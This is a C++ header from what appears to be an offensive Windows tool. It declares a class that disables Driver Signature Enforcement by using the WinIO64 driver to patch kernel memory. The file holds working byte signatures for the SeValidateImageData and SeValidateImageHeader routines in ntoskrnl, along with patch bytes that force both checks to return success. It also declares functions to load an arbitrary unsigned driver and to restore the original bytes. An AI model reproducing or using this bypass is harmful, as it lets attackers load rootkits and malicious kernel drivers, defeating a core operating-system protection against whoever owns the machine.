#pragma once
#include "dse_bypass.hpp"
#include "winio64.hpp"
#include "../core/logging.hpp"

namespace j4va {

class DseHook : public IDseBypass {
public:
    explicit DseHook(ILogger& logger);

    Result<DseInfo> disable(const std::filesystem::path& winioDriverPath) override;
    Result<bool> loadDriverAtomic(const std::filesystem::path& targetDriverPath,
                                   const std::wstring& targetSvcName);

    Result<void> restore(const DseInfo& info) override;

    void cleanup() override;

    std::string name() const override { return "DSE Hook (WinIO64)"; }
    std::string description() const override { return "Physical memory patch, fast"; }

private:
    ILogger& logger_;
    WinIo64Driver winio_;
    bool patched_ = false;
    
    uint64_t dataPa_ = 0;
    uint64_t headerPa_ = 0;
    unsigned char originalData_[6] = {};
    unsigned char originalHeader_[6] = {};

    static constexpr unsigned char SE_VALIDATE_IMAGE_DATA_PATTERN[] = {
        0x48, 0x83, 0xEC, 0x48, 0x48, 0x8B, 0x05, 0x00, 0x00, 0x00, 0x00,
        0x4C, 0x8B, 0xD1, 0x48, 0x85, 0xC0
    };
    static constexpr unsigned char SE_VALIDATE_IMAGE_HEADER_PATTERN[] = {
        0x48, 0x8B, 0xC4, 0x48, 0x89, 0x58, 0x08, 0x48, 0x89, 0x70, 0x10,
        0x57, 0x48, 0x81, 0xEC, 0xA0, 0x00, 0x00, 0x00, 0x33, 0xF6
    };

    static constexpr unsigned char PATCH_BYTES[] = { 0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3 };
    static constexpr size_t PATCH_SIZE = 6;
    static constexpr uint64_t PATTERN_SEARCH_RANGE = 0xBFFFFF;
    Result<uint64_t> findNtoskrnlBase();
};

} // namespace j4va
